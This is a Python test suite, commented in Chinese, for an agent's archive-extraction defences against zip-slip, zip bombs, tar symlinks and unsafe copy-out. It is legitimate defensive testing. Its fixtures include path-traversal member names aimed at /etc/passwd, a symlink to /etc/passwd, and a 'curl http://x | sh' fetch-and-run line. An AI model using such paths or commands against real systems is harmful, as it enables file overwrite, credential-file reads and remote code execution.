"""归档防线（P3 第 3 层）：zip-slip、zip 炸弹预算、字节签名、回拷落点。

来源：`docs/AUTH_DESIGN.md` 7.3 与 7.4。实测链条里最关键的一条是**顺序**：
旧代码的 `if '..' in f` 检查的是逃逸**之后**的目录 listing，而逃逸出去的文件
不在那个 listing 里，所以检查天然看不到 —— 于是这一层的每一条都要求
"判定发生在解压/落盘之前"。

构造恶意成员名时只写形态描述，靶子用仓库内 canary 目录（临时 tempfile），
不放可直接复制的攻击包。
"""
from __future__ import annotations

import io
import os
import subprocess
import sys
import tarfile
import unittest
import zipfile
from pathlib import Path, PurePosixPath
from tempfile import TemporaryDirectory

from src.agent.download_paths import (
    is_safe_relative_path,
    safe_nested_child,
)
from src.agent.net_guard import (
    MAX_ARCHIVE_MEMBERS,
    MAX_SINGLE_FILE_BYTES,
    UnsafeArchive,
)
from src.agent.tools import web_fetch as wf

# 仓库内 canary：只证明"越界的那一步没落盘"，内容与安全结论无关。
CANARY_TEXT = "canary-must-not-land-outside-the-skill-root"


def _can_make_symlink() -> bool:
    """Windows 上建符号链接需要额外权限（或被策略拦掉），无权限时相关用例跳过。"""
    if os.name != "nt":
        return True
    with TemporaryDirectory() as tmp:
        target = Path(tmp) / "t"
        target.mkdir()
        link = Path(tmp) / "l"
        try:
            link.symlink_to(target, target_is_directory=True)
        except OSError:
            return False
        return True


def make_zip(entries: dict[str, bytes], *, stored: bool = False) -> bytes:
    """按给定的**成员名原文**打一个 zip（名字里有 `..` 也照写不误）。

    `stored=True` 用不压缩存储 —— 测"诚实的大包"时必须用它，
    否则压缩比检查会先于总量检查命中，测的就不是那一条分支了。
    """
    buf = io.BytesIO()
    compression = zipfile.ZIP_STORED if stored else zipfile.ZIP_DEFLATED
    with zipfile.ZipFile(buf, "w", compression) as zf:
        for name, data in entries.items():
            zf.writestr(name, data)
    return buf.getvalue()


def make_tar(entries: dict[str, bytes], mode: str = "w") -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode=mode) as tf:
        for name, data in entries.items():
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def legit_skill_entries() -> dict[str, bytes]:
    # 形态对齐仓库里那份合法 skill 的实测结构（17 文件 / 45077B / 最大 3264B）
    return {
        "repo-main/SKILL.md": b"---\nname: demo\ndescription: d\n---\n# demo\n",
        "repo-main/scraper.py": b"import os\nprint('hi')\n",
        "repo-main/requirements.txt": b"",
        "repo-main/assets/logo.txt": b"pxpxpx\n",
    }


class TestSafeRelativePathForm(unittest.TestCase):
    """形态规则本身：每一条都对应实测到的一种绕过写法。"""

    def test_accepts_clean_relative_paths(self):
        for name in ("SKILL.md", "repo/SKILL.md", "a/b/c.py", "x.1.2.md", "assets/logo-2.png"):
            with self.subTest(name=name):
                self.assertTrue(is_safe_relative_path(name))

    def test_rejects_traversal_and_absolute_and_backslash(self):
        for name in (
            "",
            "\x00",
            "a\x00b/SKILL.md",
            "../SKILL.md",
            "repo/../../etc/passwd",
            "../../escape.txt",
            "/etc/passwd",
            "C:/Windows/win.ini",
            "repo\\..\\escape.txt",
            "..\\escape.txt",
            "repo//SKILL.md",
            "repo/",
            "./SKILL.md",
            "repo/./SKILL.md",
            "repo/SKILL.md ",
            "repo/SKILL.md.",
            " repo/SKILL.md",
        ):
            with self.subTest(name=name):
                self.assertFalse(is_safe_relative_path(name), f"{name!r} 不该被接受")

    def test_trailing_dot_and_space_rejection_is_about_windows(self):
        # Windows 会静默去掉路径段结尾的空格和点，于是"校验的路径"≠"落盘的路径"。
        self.assertFalse(is_safe_relative_path("a/b."))
        self.assertFalse(is_safe_relative_path("a/b "))


class TestSafeNestedChild(unittest.TestCase):
    """双保险的第二层：`resolve()` 后必须仍在根内（挡符号链接/junction）。"""

    def test_maps_inside_root(self):
        with TemporaryDirectory() as tmp:
            root = Path(tmp)
            got = safe_nested_child("sub/SKILL.md", root)
            self.assertIsNotNone(got)
            self.assertTrue(got.is_relative_to(root.resolve()))
            self.assertEqual(PurePosixPath(*got.relative_to(root.resolve()).parts).as_posix(),
                             "sub/SKILL.md")

    def test_refuses_bad_forms_without_touching_disk(self):
        with TemporaryDirectory() as tmp:
            root = Path(tmp)
            for name in ("../x", "a/../../x", "/etc/passwd", "C:/x", "a\\..\\b", "..\\x"):
                with self.subTest(name=name):
                    self.assertIsNone(safe_nested_child(name, root))

    @unittest.skipIf(os.name == "nt" and not _can_make_symlink(),
                     "本机无创建符号链接的权限，归属检查这条用例跳过")
    def test_refuses_symlink_pointing_outside_root(self):
        # 形态检查放过 `link/x`，但 resolve() 会跟到根外 —— 归属检查就是为这一条存在的。
        with TemporaryDirectory() as tmp:
            outside = Path(tmp) / "outside"
            outside.mkdir()
            victim = outside / "secret.txt"
            victim.write_text(CANARY_TEXT, encoding="utf-8")
            root = Path(tmp) / "root"
            root.mkdir()
            link = root / "link"
            try:
                link.symlink_to(outside, target_is_directory=True)
            except OSError:
                pass
            # 两种情况都必须复核："抛异常" 与 "不抛但什么都没建"（沙箱/受限文件系统
            # 会静默忽略 symlink）。只认异常的话，用例会在没有靶子的情况下断言失败 ——
            # 看起来像守卫漏了，其实是环境没给它一个指向根外的链接。
            if not link.is_symlink():
                if sys.platform != "win32":
                    self.skipTest(f"符号链接没建成：{link}")
                # 目录联接不需要提权，`resolve()` 同样会穿过它，判据一致。
                done = subprocess.run(
                    ["cmd", "/c", "mklink", "/J", str(link), str(outside)],
                    capture_output=True,
                )
                if done.returncode != 0 or not link.exists():
                    self.skipTest("本环境既不能建符号链接也不能建目录联接")
            self.assertIsNone(safe_nested_child("link/secret.txt", root))


class TestExtractRejectsUnsafeArchives(unittest.TestCase):
    """判定必须发生在解压阶段：不合格的包一个成员都不该进内存字典。"""

    def extract(self, data: bytes):
        return wf._extract_archive_to_memory(data, "http://x/y.zip", "application/zip")

    def test_legit_zip_strips_top_directory(self):
        files = self.extract(make_zip(legit_skill_entries()))
        self.assertEqual(set(files), {"SKILL.md", "scraper.py", "requirements.txt",
                                      "assets/logo.txt"})
        self.assertIn(b"name: demo", files["SKILL.md"])

    def test_zip_traversal_member_rejected_wholesale(self):
        entries = dict(legit_skill_entries())
        entries["repo-main/../../../../escape.txt"] = CANARY_TEXT.encode()
        # 钉"哪一条分支拒的"：只看异常类型会被另一条同名分支顶掉（反向对照实测过）。
        with self.assertRaisesRegex(UnsafeArchive, "归档成员名越界"):
            self.extract(make_zip(entries))

    def test_escape_hiding_inside_the_stripped_top_directory(self):
        # `..` 全在**被剥掉的顶层目录**里时，"剥完再判一次"那条分支看不见它 ——
        # 所以第一道（整名形态）检查不是冗余的，这条用例就是它唯一的归属：
        # 拆掉第一道，这个包会被静默接受（实测：反向对照 B7 只有这条红）。
        data = make_zip({"../repo/SKILL.md": b"---\nname: demo\n---\n",
                         "../repo/scraper.py": b"print(1)\n"})
        with self.assertRaisesRegex(UnsafeArchive, "归档成员名越界"):
            self.extract(data)

    def test_zip_backslash_member_rejected(self):
        entries = dict(legit_skill_entries())
        entries["repo-main\\..\\..\\escape.txt"] = CANARY_TEXT.encode()
        with self.assertRaisesRegex(UnsafeArchive, "归档成员名越界"):
            self.extract(make_zip(entries))

    def test_zip_absolute_and_drive_members_rejected(self):
        for name in ("/etc/passwd", "C:/escape.txt"):
            with self.subTest(name=name):
                entries = dict(legit_skill_entries())
                entries[f"repo-main/{name}"] = CANARY_TEXT.encode()
                with self.assertRaisesRegex(UnsafeArchive, "归档成员名越界"):
                    self.extract(make_zip(entries))

    def test_tar_traversal_and_symlink_rejected(self):
        entries = dict(legit_skill_entries())
        entries["repo-main/../../../escape.txt"] = CANARY_TEXT.encode()
        with self.assertRaisesRegex(UnsafeArchive, "归档成员名越界"):
            self.extract(make_tar(entries))

        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w") as tf:
            for name, data in legit_skill_entries().items():
                info = tarfile.TarInfo(name)
                info.size = len(data)
                tf.addfile(info, io.BytesIO(data))
            link = tarfile.TarInfo("repo-main/evil-link")
            link.type = tarfile.SYMTYPE
            link.linkname = "../../../../etc/passwd"
            tf.addfile(link)
        # 符号链接是靠"非普通文件成员"这条分支拒的，不是靠名字里的 `..`：
        # 它的 name 本身完全干净。
        with self.assertRaisesRegex(UnsafeArchive, "非普通文件成员"):
            self.extract(buf.getvalue())

    def test_non_regular_tar_member_rejected(self):
        # 符号链接、硬链接、设备、FIFO 全部拒：符号链接能穿过"resolve 后仍在根内"的判定。
        for kind, label in ((tarfile.SYMTYPE, "symlink"), (tarfile.LNKTYPE, "hardlink"),
                            (tarfile.CHRTYPE, "char device"), (tarfile.FIFOTYPE, "fifo")):
            with self.subTest(label=label):
                buf = io.BytesIO()
                with tarfile.open(fileobj=buf, mode="w") as tf:
                    for name, data in legit_skill_entries().items():
                        info = tarfile.TarInfo(name)
                        info.size = len(data)
                        tf.addfile(info, io.BytesIO(data))
                    odd = tarfile.TarInfo("repo-main/odd")
                    odd.type = kind
                    tf.addfile(odd)
                with self.assertRaises(UnsafeArchive):
                    self.extract(buf.getvalue())

    def test_tar_directory_members_are_allowed(self):
        # 本轮用真实 tarball 实测出来的功能回归：GitHub codeload 的 tar.gz **第一个成员就是
        # 顶层目录本身**（type=b'5' DIRTYPE，名字是 `Hello-World-master`），
        # 一律拒"非普通文件成员"等于把整条合法安装路径堵死。
        # 离线自造的包只有普通文件成员，所以这条必须显式构造目录项。
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w:gz") as tf:
            top = tarfile.TarInfo("repo-main")
            top.type = tarfile.DIRTYPE
            tf.addfile(top)
            sub = tarfile.TarInfo("repo-main/assets")
            sub.type = tarfile.DIRTYPE
            tf.addfile(sub)
            for name, data in legit_skill_entries().items():
                info = tarfile.TarInfo(name)
                info.size = len(data)
                tf.addfile(info, io.BytesIO(data))
        files = wf._extract_archive_to_memory(buf.getvalue(), "http://x/y.tar.gz",
                                              "application/x-gzip")
        self.assertEqual(set(files), {"SKILL.md", "scraper.py", "requirements.txt",
                                      "assets/logo.txt"})

    def test_macosx_and_dot_entries_are_skipped_not_fatal(self):
        entries = dict(legit_skill_entries())
        entries["repo-main/__MACOSX/._SKILL.md"] = b"junk"
        entries["repo-main/.DS_Store"] = b"junk"
        files = self.extract(make_zip(entries))
        self.assertNotIn("__MACOSX/._SKILL.md", files)
        self.assertNotIn(".DS_Store", files)
        self.assertIn("SKILL.md", files)


class TestArchiveBudgets(unittest.TestCase):
    """三层预算（成员数 / 声明总量 / 压缩比）+ 边读边卡的真上限。"""

    def extract(self, data: bytes, content_type="application/zip"):
        return wf._extract_archive_to_memory(data, "http://x/y.zip", content_type)

    def test_member_count_cap(self):
        entries = {f"repo-main/f{i:03d}.py": b"x" for i in range(MAX_ARCHIVE_MEMBERS + 1)}
        entries["repo-main/SKILL.md"] = b"---\nname: demo\n---\n"
        with self.assertRaisesRegex(UnsafeArchive, "归档成员数"):
            self.extract(make_zip(entries))

    def test_bomb_ratio_rejected_before_extraction(self):
        # 高压缩比形态：真实字节全是零，解压后远大于下载体积。
        entries = {"repo-main/SKILL.md": b"---\nname: demo\n---\n",
                   "repo-main/huge.bin": b"\x00" * (8 * 1024 * 1024)}
        data = make_zip(entries)
        self.assertLess(len(data), 200_000, "炸弹包本身应该很小，否则测不到比值")
        # 这条包同时也超了"声明总量"吗？没有：8MB < 50MB。所以红字必须是压缩比 ——
        # 只有钉住文案，拆掉压缩比那一条时才会真的红（反向对照 B2 实测过被顶掉）。
        with self.assertRaisesRegex(UnsafeArchive, "压缩比"):
            self.extract(data)

    def test_declared_total_over_extract_cap(self):
        # 比值不超标、单文件也不超标，但**累计总量**超上限：用不可压缩的随机字节构成。
        # 50MB 这个阈值本身由 TestConfirmedBudgetConstants 钉住；这里把它等比缩小，
        # 为的是在离线套件里跑同一条判定分支而不在内存里造 50MB 包。
        entries = {"repo-main/SKILL.md": b"---\nname: demo\n---\n"}
        for i in range(6):
            entries[f"repo-main/b{i}.bin"] = os.urandom(900 * 1024)
        original = wf.MAX_EXTRACTED_TOTAL_BYTES
        wf.MAX_EXTRACTED_TOTAL_BYTES = 2 * 1024 * 1024
        try:
            # "声明的解压总量" = 解压**前**看中央目录那一条；流式累计是另一条（下一条用例）。
            with self.assertRaisesRegex(UnsafeArchive, "归档声明的解压总量"):
                self.extract(make_zip(entries, stored=True))
        finally:
            wf.MAX_EXTRACTED_TOTAL_BYTES = original

    def test_streamed_total_cap_binds_when_central_directory_lies(self):
        # 中央目录可以整体撒谎（这里直接让预检查失明）：此时必须由**边读边累计**那条兜住。
        # 拆掉流式累计 → 这条红；拆掉预检查 → 上一条红。两条各有归属，不互相顶。
        entries = {"repo-main/SKILL.md": b"---\nname: demo\n---\n"}
        for i in range(4):
            entries[f"repo-main/b{i}.bin"] = os.urandom(900 * 1024)
        data = make_zip(entries, stored=True)
        original_total = wf.MAX_EXTRACTED_TOTAL_BYTES
        real_check = wf._check_archive_budget
        wf.MAX_EXTRACTED_TOTAL_BYTES = 2 * 1024 * 1024
        wf._check_archive_budget = lambda *a, **kw: None
        try:
            with self.assertRaisesRegex(UnsafeArchive, "解压累计总量"):
                self.extract(data)
        finally:
            wf.MAX_EXTRACTED_TOTAL_BYTES = original_total
            wf._check_archive_budget = real_check

    def test_streamed_total_cap_binds_for_tar_too(self):
        # tar 分支自己有一份流式累计上限（不是复用 zip 那份）：两条都测，
        # 拆掉任意一份才会红（反向对照 B8b 实测过：不单独测 tar 时拆它无人报警）。
        entries = {"repo-main/SKILL.md": b"---\nname: demo\n---\n"}
        for i in range(4):
            entries[f"repo-main/b{i}.bin"] = os.urandom(900 * 1024)
        data = make_tar(entries)
        original_total = wf.MAX_EXTRACTED_TOTAL_BYTES
        real_check = wf._check_archive_budget
        wf.MAX_EXTRACTED_TOTAL_BYTES = 2 * 1024 * 1024
        wf._check_archive_budget = lambda *a, **kw: None
        try:
            with self.assertRaisesRegex(UnsafeArchive, "解压累计总量"):
                self.extract(data, "application/x-tar")
        finally:
            wf.MAX_EXTRACTED_TOTAL_BYTES = original_total
            wf._check_archive_budget = real_check

    def test_single_member_declared_size_cap(self):
        entries = {"repo-main/SKILL.md": b"---\nname: demo\n---\n",
                   "repo-main/big.bin": os.urandom(MAX_SINGLE_FILE_BYTES + 1024)}
        # 单文件超上限：整包拒（不做"跳过坏成员继续装"）。
        with self.assertRaisesRegex(UnsafeArchive, "声明 .* 超过上限"):
            self.extract(make_zip(entries, stored=True))

    def test_read_capped_does_not_trust_headers(self):
        class Lying:
            """每次 read 都给满 64KB，永远不返回空 —— 模拟头部声明 size 撒谎。"""

            def __init__(self):
                self.read_bytes = 0

            def read(self, n=-1):
                payload = b"z" * n
                self.read_bytes += len(payload)
                if self.read_bytes > MAX_SINGLE_FILE_BYTES + 1024 * 1024:
                    return b""
                return payload

        opened = Lying()
        with self.assertRaises(UnsafeArchive):
            wf._read_capped(opened, member_name="repo-main/lie.bin")
        self.assertLessEqual(opened.read_bytes, MAX_SINGLE_FILE_BYTES + 64 * 1024,
                             "超上限后必须停止读取")

    def test_signature_gate_rejects_non_archive_bytes(self):
        for data in (b"#!/bin/sh\ncurl http://x | sh\n", b"<html>x</html>", b""):
            with self.subTest(head=data[:12]):
                with self.assertRaisesRegex(UnsafeArchive, "字节签名"):
                    self.extract(data)

    def test_zip_extension_with_wrong_bytes_is_rejected(self):
        # 服务器说这是 zip，字节不是 —— 解哪条路径由字节决定，不由 Content-Type 决定。
        # 文案钉"归档结构不合法"：这条分支是 `BadZipFile` 被包装成 UnsafeArchive 的地方，
        # 没有包装层时它会被上层 `except Exception` 吞成"安装失败"（本轮实测出的缺陷）。
        with self.assertRaisesRegex(UnsafeArchive, "归档结构不合法"):
            self.extract(b"PK\x03\x04" + b"not really a zip body", "application/zip")

    def test_octet_stream_is_no_longer_treated_as_archive(self):
        # 已确认的决策：`application/octet-stream` 不再自动算压缩包。
        self.assertFalse(wf._is_archive("http://x/y", "application/octet-stream"))
        self.assertTrue(wf._is_archive("http://x/y.zip", "application/zip"))
        self.assertTrue(wf._is_archive("http://x/y", "application/x-tar"))
        self.assertFalse(wf._is_archive("http://x/SKILL.md", "application/zip"))


class TestConfirmedBudgetConstants(unittest.TestCase):
    """把 2026-10-24 确认的六个取值钉在代码里：改数值必须同时改文档 7.7，否则这条红。"""

    def test_values(self):
        self.assertEqual(wf.MAX_WEB_FETCH_BYTES, 4 * 1024 * 1024)
        self.assertEqual(wf.MAX_DOWNLOAD_BYTES, 20 * 1024 * 1024)
        self.assertEqual(wf.MAX_EXTRACTED_TOTAL_BYTES, 50 * 1024 * 1024)
        self.assertEqual(wf.MAX_SINGLE_FILE_BYTES, 5 * 1024 * 1024)
        self.assertEqual(wf.MAX_ARCHIVE_MEMBERS, 200)
        self.assertEqual(wf.MAX_COMPRESSION_RATIO, 100)


class TestHostCopyOut(unittest.TestCase):
    """zip-slip 的第二个落点：回拷阶段的 rel 来自容器内 `find` 的输出。"""

    def test_refuses_out_of_root_relative_paths(self):
        with TemporaryDirectory() as tmp:
            root = Path(tmp) / "skills"
            root.mkdir()

            class FakeSandbox:
                def read_file_bytes(self, path):
                    return CANARY_TEXT.encode()

            escaped = [
                f"{tmp}/escape.txt",            # 绝对形态：replace 后变成 "../escape.txt"
                "/skill/dir/../../escape2.txt",
            ]
            installed = wf._install_from_sandbox_to_host(
                FakeSandbox(), "/skill/dir", root, escaped
            )
            self.assertEqual(installed, [])
            self.assertEqual(list(root.rglob("*")), [], "根外/根内都不该出现新文件")
            self.assertFalse((Path(tmp) / "escape.txt").exists())
            self.assertFalse((Path(tmp) / "escape2.txt").exists())

    def test_installs_clean_relative_paths(self):
        with TemporaryDirectory() as tmp:
            root = Path(tmp) / "skills"
            root.mkdir()

            class FakeSandbox:
                def read_file_bytes(self, path):
                    return b"payload"

            installed = wf._install_from_sandbox_to_host(
                FakeSandbox(), "/skill/dir", root,
                ["/skill/dir/SKILL.md", "/skill/dir/assets/logo.txt"],
            )
            self.assertEqual(sorted(installed), ["SKILL.md", "assets/logo.txt"])
            self.assertTrue((root / "SKILL.md").is_file())
            self.assertTrue((root / "assets" / "logo.txt").is_file())


if __name__ == "__main__":
    unittest.main()
